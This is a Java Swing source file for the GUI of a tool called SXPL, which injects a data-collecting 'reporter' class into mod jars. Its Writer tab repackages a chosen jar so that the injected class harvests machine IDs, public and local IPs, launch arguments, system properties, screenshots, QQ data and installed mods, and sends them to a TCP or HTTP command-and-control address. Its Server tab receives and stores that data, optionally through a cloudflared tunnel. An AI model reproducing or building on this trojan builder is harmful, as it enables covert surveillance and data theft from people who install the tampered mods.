package plz.lizi.sxpl;

import java.awt.BorderLayout;
import java.awt.Component;
import java.awt.Dimension;
import java.awt.FlowLayout;
import java.awt.Font;
import java.awt.GridBagConstraints;
import java.awt.GridBagLayout;
import java.awt.Insets;
import java.awt.event.ActionListener;
import java.awt.event.WindowAdapter;
import java.awt.event.WindowEvent;
import java.io.File;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import javax.swing.BorderFactory;
import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JFileChooser;
import javax.swing.JFrame;
import javax.swing.JLabel;
import javax.swing.JOptionPane;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JTabbedPane;
import javax.swing.JTextArea;
import javax.swing.JTextField;
import javax.swing.SwingUtilities;
import javax.swing.UIManager;
import javax.swing.WindowConstants;
import javax.swing.border.TitledBorder;
import javax.swing.filechooser.FileNameExtensionFilter;

@SuppressWarnings("unused")
public final class Gui {
    private final Settings settings;
    private final JFrame frame = new JFrame("SXPL");
    private final JTabbedPane tabs = new JTabbedPane();
    private final JTextArea logArea = new JTextArea(12, 80);
    private final TitledBorder logBorder = new TitledBorder("Log");
    private final List<Option> options = new ArrayList<>();
    private final Map<String, JCheckBox> uploadBoxes = new LinkedHashMap<>();
    private final JTextField reporterField = text("reporter", "");
    private final JTextField inField = path("inJar", "");
    private final JTextField outField = path("outJar", "");
    private final JTextField tcpField = text("tcp", "");
    private final JTextField httpField = text("http", "");
    private final JCheckBox readmeBox = check("readme", "Write README disclaimer", true);
    private final JCheckBox testModeBox = check("testMode", "Test mode", false);
    private final JCheckBox machineCodeBox = uploadCheck("machineCode");
    private final JCheckBox winPosBox = uploadCheck("winPos");
    private final JCheckBox publicIpBox = uploadCheck("publicIp");
    private final JCheckBox ipsBox = uploadCheck("ips");
    private final JCheckBox argsBox = uploadCheck("args");
    private final JCheckBox propertiesBox = uploadCheck("properties");
    private final JCheckBox screenBox = uploadCheck("screen");
    private final JCheckBox qqBox = uploadCheck("qq");
    private final JCheckBox modsBox = uploadCheck("mods");
    private final JTextField serverTcpField = text("serverTcp", "6767");
    private final JTextField serverHttpField = text("serverHttp", "9178");
    private final JTextField hostField = text("host", "");
    private final JTextField dataField = path("data", defaultData());
    private final JCheckBox compactBox = check("compact", "Compact, no indent", false);
    private final JCheckBox sortBox = check("sort", "Sort keys", false);
    private final JCheckBox asciiBox = check("ascii", "ASCII only, \\uXXXX escapes", false);
    private final JCheckBox cloudflaredBox = check("cloudflared", "Use built-in cloudflared", false);
    private final JButton injectButton;
    private final JButton useCloudflaredButton;
    private final JButton startButton;
    private final JButton stopButton;
    private final javax.swing.Timer saveTimer = new javax.swing.Timer(400, e -> saveSettings());
    private volatile Thread serverWorker;
    private volatile boolean serverCancelled;

    private Gui(Settings settings) {
        this.settings = settings;
        this.injectButton = button("Inject", e -> runWriter());
        this.useCloudflaredButton = button("Use cloudflared config", e -> useCloudflaredConfig());
        this.startButton = button("Start", e -> runServer());
        this.stopButton = button("Stop", e -> stopServer());
        build();
        loadSettings();
        installAutoSave();
        Main.setLogSink(this::appendLog);
        Main.setNoticeSink(this::notice);
    }

    public static void launch() {
        try {
            UIManager.setLookAndFeel(UIManager.getSystemLookAndFeelClassName());
        } catch (Exception ignored) {
        }
        SwingUtilities.invokeLater(() -> new Gui(Settings.load()).show());
    }

    private void show() {
        frame.setVisible(true);
        appendLog("Settings file: " + settings.file().getAbsolutePath());
    }

    private void setWindowIcon() {
        try (java.io.InputStream in = Gui.class.getResourceAsStream("/assets/sxpl.png")) {
            if (in != null) {
                java.awt.Image icon = javax.imageio.ImageIO.read(in);
                if (icon != null) {
                    frame.setIconImage(icon);
                }
            }
        } catch (Exception ignored) {
        }
    }

    private void build() {
        setWindowIcon();
        frame.setDefaultCloseOperation(WindowConstants.DO_NOTHING_ON_CLOSE);
        frame.addWindowListener(new WindowAdapter() {
            @Override
            public void windowClosing(WindowEvent e) {
                quit();
            }
        });
        tabs.addTab("Writer", writerPanel());
        tabs.addTab("Server", serverPanel());
        logArea.setEditable(false);
        logArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        JScrollPane logScroll = new JScrollPane(logArea);
        logScroll.setBorder(logBorder);
        JPanel bottom = new JPanel(new FlowLayout(FlowLayout.RIGHT));
        bottom.add(button("Clear", e -> logArea.setText("")));
        stopButton.setEnabled(false);
        frame.add(tabs, BorderLayout.NORTH);
        frame.add(logScroll, BorderLayout.CENTER);
        frame.add(bottom, BorderLayout.SOUTH);
        frame.pack();
        frame.setMinimumSize(new Dimension(640, 520));
        frame.setLocationRelativeTo(null);
    }

    private JPanel writerPanel() {
        JPanel panel = form();
        int row = 0;
        addRow(panel, row++, "Reporter class", reporterField, null, "Fully qualified name, for example a.b.c.D");
        addRow(panel, row++, "Input jar", inField, button("Browse...", e -> chooseFile(inField, false)), "The mod jar to read");
        addRow(panel, row++, "Output jar", outField, button("Browse...", e -> chooseFile(outField, true)), "Where the injected jar is written, the input stays untouched");
        addRow(panel, row++, "TCP address", tcpField, null, "host:port, for example 1.2.3.4:6767");
        addRow(panel, row++, "HTTP address", httpField, null, "http://host:port/, for example http://c2.example:9178/");
        addRow(panel, row++, null, readmeBox, null, "Prepend the disclaimer to README in the jar, or add one if there is none");
        addRow(panel, row++, null, testModeBox, null, "Print errors caught inside the injected class; for testing only, off by default");
        JPanel uploadPanel = new JPanel(new java.awt.GridLayout(0, 4, 0, 0));
        for (JCheckBox box : uploadBoxes.values()) {
            uploadPanel.add(box);
        }
        addRow(panel, row++, "Upload data", uploadPanel, null, "Which data the injected class collects, default all");
        addRow(panel, row++, null, injectButton, null, null);
        return panel;
    }

    private JPanel serverPanel() {
        JPanel panel = form();
        int row = 0;
        addRow(panel, row++, "Server host", hostField, null, "Public IP or domain that clients reach, for reference only; the cloudflared button does not use it.");
        addRow(panel, row++, "TCP port(s)", serverTcpField, null, "6767, or several as 6767;7000");
        addRow(panel, row++, "HTTP port(s)", serverHttpField, null, "6767, or several as 6767;7000");
        addRow(panel, row++, "Data folder", dataField, button("Browse...", e -> chooseDir(dataField)), "Received files are stored here");
        JPanel format = new JPanel(new FlowLayout(FlowLayout.LEFT, 0, 0));
        format.add(compactBox);
        format.add(sortBox);
        format.add(asciiBox);
        addRow(panel, row++, "JSON output", format, null, null);
        addRow(panel, row++, null, cloudflaredBox, null, "Temporary public URL via the bundled cloudflared. Slow and often times out from mainland China.");
        addRow(panel, row++, null, useCloudflaredButton, null, "Fill the HTTP address on the Writer tab with the cloudflared public URL; TCP is left empty");
        JPanel actions = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 0));
        actions.add(startButton);
        actions.add(stopButton);
        addRow(panel, row++, null, actions, null, null);
        return panel;
    }

    private JPanel form() {
        JPanel panel = new JPanel(new GridBagLayout());
        panel.setBorder(BorderFactory.createEmptyBorder(10, 10, 10, 10));
        return panel;
    }

    private void addRow(JPanel panel, int row, String label, Component field, Component extra, String tip) {
        GridBagConstraints c = new GridBagConstraints();
        c.gridy = row;
        c.insets = new Insets(4, 4, 4, 4);
        if (label != null) {
            c.gridx = 0;
            c.anchor = GridBagConstraints.WEST;
            panel.add(new JLabel(label), c);
        }
        c.gridx = 1;
        c.weightx = 1;
        c.fill = GridBagConstraints.HORIZONTAL;
        if (tip != null && field instanceof javax.swing.JComponent) {
            ((javax.swing.JComponent) field).setToolTipText(tip);
        }
        panel.add(field, c);
        if (extra != null) {
            c.gridx = 2;
            c.weightx = 0;
            c.fill = GridBagConstraints.NONE;
            panel.add(extra, c);
        }
    }

    private JButton button(String text, ActionListener action) {
        JButton button = new JButton(text);
        button.addActionListener(action);
        return button;
    }

    private static String nativePath(String value) {
        if (value == null || File.separatorChar == '/') {
            return value;
        }
        return value.replace('/', File.separatorChar);
    }

    private static String storePath(String value) {
        return value == null ? null : value.replace('\\', '/');
    }

    private static String defaultData() {
        return new File(System.getProperty("user.dir", "."), "data").getAbsolutePath();
    }

    private enum Kind {
        TEXT, PATH, BOOL
    }
    private static final class Option {
        private final String key;
        private final javax.swing.JComponent control;
        private final Object def;
        private final Kind kind;

        Option(String key, javax.swing.JComponent control, Object def, Kind kind) {
            this.key = key;
            this.control = control;
            this.def = def;
            this.kind = kind;
        }

        void load(Settings settings) {
            if (kind == Kind.BOOL) {
                ((JCheckBox) control).setSelected(settings.getBoolean(key, (Boolean) def));
            } else if (kind == Kind.PATH) {
                ((JTextField) control).setText(nativePath(settings.get(key, (String) def)));
            } else {
                ((JTextField) control).setText(settings.get(key, (String) def));
            }
        }

        void save(Settings settings) {
            if (kind == Kind.BOOL) {
                settings.setBoolean(key, ((JCheckBox) control).isSelected());
            } else if (kind == Kind.PATH) {
                settings.set(key, storePath(((JTextField) control).getText().trim()));
            } else {
                settings.set(key, ((JTextField) control).getText().trim());
            }
        }

        void watch(javax.swing.Timer timer) {
            if (kind == Kind.BOOL) {
                ((JCheckBox) control).addItemListener(e -> timer.restart());
            } else {
                ((JTextField) control).getDocument().addDocumentListener(new javax.swing.event.DocumentListener() {
                    @Override
                    public void insertUpdate(javax.swing.event.DocumentEvent e) {
                        timer.restart();
                    }

                    @Override
                    public void removeUpdate(javax.swing.event.DocumentEvent e) {
                        timer.restart();
                    }

                    @Override
                    public void changedUpdate(javax.swing.event.DocumentEvent e) {
                        timer.restart();
                    }
                });
            }
        }
    }

    private JTextField text(String key, String def) {
        JTextField field = new JTextField(30);
        options.add(new Option(key, field, def, Kind.TEXT));
        return field;
    }

    private JTextField path(String key, String def) {
        JTextField field = new JTextField(30);
        options.add(new Option(key, field, def, Kind.PATH));
        return field;
    }

    private JCheckBox check(String key, String label, boolean def) {
        JCheckBox box = new JCheckBox(label, def);
        options.add(new Option(key, box, Boolean.valueOf(def), Kind.BOOL));
        return box;
    }

    private JCheckBox uploadCheck(String name) {
        JCheckBox box = check("up_" + name, name, true);
        uploadBoxes.put(name, box);
        return box;
    }

    private void loadSettings() {
        for (Option option : options) {
            option.load(settings);
        }
    }

    private void installAutoSave() {
        saveTimer.setRepeats(false);
        for (Option option : options) {
            option.watch(saveTimer);
        }
    }

    private void saveSettings() {
        for (Option option : options) {
            option.save(settings);
        }
        if (!settings.save()) {
            appendLog("Saving settings failed: " + settings.file().getAbsolutePath());
        }
    }

    private void runWriter() {
        String reporter = reporterField.getText().trim();
        if (reporter.isEmpty()) {
            error("Please fill in the reporter class.");
            return;
        }
        String inText = inField.getText().trim();
        File in = new File(inText);
        if (inText.isEmpty() || !in.isFile()) {
            error("Please pick an input jar that exists.");
            return;
        }
        String outText = outField.getText().trim();
        if (outText.isEmpty()) {
            error("Please fill in the output jar.");
            return;
        }
        if (tcpField.getText().trim().isEmpty() && httpField.getText().trim().isEmpty()) {
            error("Please fill in the TCP address or the HTTP address.");
            return;
        }
        String upload = uploadSpec();
        if (upload.isEmpty()) {
            error("Please select at least one upload item.");
            return;
        }
        saveSettings();
        injectButton.setEnabled(false);
        Main.configureWriter(reporter, in, new File(outText), tcpField.getText(), httpField.getText(), readmeBox.isSelected(), testModeBox.isSelected(), upload);
        Thread worker = new Thread(() -> {
            boolean done;
            try {
                done = Main.runWriter();
            } catch (Throwable t) {
                done = false;
                appendLog("Write failed: " + t);
            }
            boolean finished = done;
            SwingUtilities.invokeLater(() -> {
                injectButton.setEnabled(true);
                if (finished) {
                    appendLog("Injection finished.");
                } else {
                    error("Injection failed, see the log.");
                }
            });
        }, "sxpl-writer");
        worker.setDaemon(true);
        worker.start();
    }

    private static List<String> ports(String text) {
        List<String> list = new ArrayList<String>();
        for (String part : text.split("[;,\\s]+", -1)) {
            String p = part.trim();
            if (p.isEmpty()) {
                continue;
            }
            try {
                int port = Integer.parseInt(p);
                if (port > 0 && port <= 65535) {
                    list.add(String.valueOf(port));
                }
            } catch (Exception ignored) {
            }
        }
        return list;
    }

    private String serverSpec() {
        List<String> parts = new ArrayList<String>();
        for (String port : ports(serverTcpField.getText())) {
            parts.add("tcp:" + port);
        }
        for (String port : ports(serverHttpField.getText())) {
            parts.add("http:" + port);
        }
        return String.join(";", parts);
    }

    private String uploadSpec() {
        StringBuilder sb = new StringBuilder();
        for (Map.Entry<String, JCheckBox> entry : uploadBoxes.entrySet()) {
            if (!entry.getValue().isSelected()) {
                continue;
            }
            if (sb.length() > 0) {
                sb.append(',');
            }
            sb.append(entry.getKey());
        }
        return sb.toString();
    }

    private void useCloudflaredConfig() {
        String tunnel = Main.tunnelPublicUrl();
        if (tunnel == null || tunnel.isEmpty()) {
            error("No cloudflared public URL yet. Start the server with cloudflared enabled first.");
            return;
        }
        tcpField.setText("");
        httpField.setText(tunnel.endsWith("/") ? tunnel : tunnel + "/");
        saveSettings();
        appendLog("Loaded cloudflared config: HTTP " + httpField.getText() + ".");
    }

    private void runServer() {
        String spec = serverSpec();
        if (spec.isEmpty()) {
            error("No usable port.");
            return;
        }
        String dataText = dataField.getText().trim();
        File data = dataText.isEmpty() ? new File("data") : new File(dataText);
        saveSettings();
        startButton.setEnabled(false);
        stopButton.setEnabled(true);
        serverCancelled = false;
        int indent = compactBox.isSelected() ? -1 : 1;
        boolean sort = sortBox.isSelected();
        boolean ascii = asciiBox.isSelected();
        boolean cloudflared = cloudflaredBox.isSelected();
        Thread worker = new Thread(() -> {
            boolean started;
            try {
                started = Main.startServer(spec, data, indent, sort, ascii, cloudflared);
            } catch (Throwable t) {
                started = false;
                appendLog("Server failed: " + t);
            }
            boolean ok = started;
            boolean cancelled = !ok && (serverCancelled || Thread.currentThread().isInterrupted());
            SwingUtilities.invokeLater(() -> {
                boolean running = Main.isServing();
                startButton.setEnabled(!running);
                stopButton.setEnabled(running);
                if (ok && running) {
                    appendLog("Server started.");
                } else if (cancelled) {
                    appendLog("Server start cancelled.");
                } else if (ok) {
                    appendLog("Server started and stopped again.");
                } else {
                    error("Server failed to start, see the log.");
                }
            });
        }, "sxpl-server");
        serverWorker = worker;
        worker.setDaemon(true);
        worker.start();
    }

    private void stopServer() {
        serverCancelled = true;
        Thread starting = serverWorker;
        if (starting != null && starting.isAlive()) {
            starting.interrupt();
        }
        Thread worker = new Thread(() -> {
            Main.stopServer();
            SwingUtilities.invokeLater(() -> {
                boolean running = Main.isServing();
                startButton.setEnabled(!running);
                stopButton.setEnabled(running);
                appendLog("Server stopped.");
            });
        }, "sxpl-server-stop");
        worker.setDaemon(true);
        worker.start();
    }

    private void quit() {
        saveSettings();
        Thread starting = serverWorker;
        if (starting != null && starting.isAlive()) {
            starting.interrupt();
        }
        Main.stopServer();
        frame.dispose();
        System.exit(0);
    }

    private void chooseFile(JTextField target, boolean save) {
        JFileChooser chooser = new JFileChooser();
        chooser.setDialogTitle("Select a jar");
        chooser.setFileFilter(new FileNameExtensionFilter("JAR files", "jar"));
        String current = target.getText().trim();
        if (!current.isEmpty()) {
            chooser.setSelectedFile(new File(current));
        }
        int result = save ? chooser.showSaveDialog(frame) : chooser.showOpenDialog(frame);
        if (result != JFileChooser.APPROVE_OPTION) {
            return;
        }
        File file = chooser.getSelectedFile();
        if (save && !file.getName().toLowerCase(Locale.ROOT).endsWith(".jar")) {
            file = new File(file.getParentFile(), file.getName() + ".jar");
        }
        target.setText(file.getAbsolutePath());
    }

    private void chooseDir(JTextField target) {
        JFileChooser chooser = new JFileChooser();
        chooser.setDialogTitle("Select a folder");
        chooser.setFileSelectionMode(JFileChooser.DIRECTORIES_ONLY);
        String current = target.getText().trim();
        if (!current.isEmpty()) {
            chooser.setCurrentDirectory(new File(current));
        }
        if (chooser.showOpenDialog(frame) == JFileChooser.APPROVE_OPTION) {
            target.setText(chooser.getSelectedFile().getAbsolutePath());
        }
    }

    private void error(String message) {
        JOptionPane.showMessageDialog(frame, message, "SXPL", JOptionPane.WARNING_MESSAGE);
    }

    private void notice(String message) {
        SwingUtilities.invokeLater(() -> JOptionPane.showMessageDialog(frame, message, "SXPL", JOptionPane.WARNING_MESSAGE));
    }

    private void appendLog(String line) {
        if (line == null) {
            return;
        }
        SwingUtilities.invokeLater(() -> {
            logArea.append(line + System.lineSeparator());
            logArea.setCaretPosition(logArea.getDocument().getLength());
        });
    }
}
